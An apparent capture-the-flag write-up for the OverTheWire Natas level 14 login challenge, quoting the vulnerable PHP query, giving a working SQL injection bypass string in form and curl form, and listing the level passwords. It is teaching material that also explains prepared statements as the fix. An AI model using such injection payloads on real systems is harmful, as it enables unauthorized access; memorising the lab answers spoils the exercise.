INSTRUCTION:

http://natas14.natas.labs.overthewire.org
username: natas14   password: Lg96M10TdfaPyVBkJdjymbllQ5L6qdl1
A proper login form now: username + password fields. "View sourcecode" available. Goal: natas15 password.

SOLUTION:

source shows the query built by string-concatenation:
  $query = "SELECT * from users WHERE username=\"".$_REQUEST["username"]."\" AND password=\"".$_REQUEST["password"]."\"";
if the query returns any row, access is granted. my input goes straight into the SQL inside double quotes, so i can inject. classic auth bypass: make the WHERE always true.

i put in the username field:
  " OR 1=1 -- -
(and anything in password). the query becomes:
  SELECT * from users WHERE username="" OR 1=1 -- -" AND password="..."
the " closes their string, OR 1=1 is always true, and -- - comments out the rest (the trailing AND password check). so the WHERE matches every row -> access granted.

(you can do it right in the form fields, or curl --data "username=\" OR 1=1 -- -&password=x"). the page returns:
The password for natas15 is AwWj0w5cvxrZiONgZ9J5stNVkmxdk39J

password for natas15:
AwWj0w5cvxrZiONgZ9J5stNVkmxdk39J

KNOWLEDGE:

SQL injection = user input concatenated into an SQL query so the input changes the query's STRUCTURE, not just its data. closing the quote ("/' depending on the code) then adding OR 1=1 makes the condition always true; -- (with a trailing space, MySQL needs the space, so I use "-- -") or # comments out whatever follows. the real fix is PARAMETERIZED QUERIES / prepared statements, where input is bound as a value and can never become SQL syntax. never build queries by gluing strings together.
